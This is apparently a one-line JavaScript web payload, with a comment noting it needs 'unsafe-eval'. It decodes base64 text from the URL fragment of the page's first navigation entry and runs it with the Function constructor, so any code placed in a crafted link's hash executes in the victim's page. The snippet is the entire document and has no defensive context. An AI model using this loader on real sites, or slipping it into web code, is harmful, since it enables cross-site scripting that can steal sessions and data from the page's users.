// requires unsafe-eval
//

Function(atob((new URL(navigation.entries()[0].url)).hash.slice(1)))();
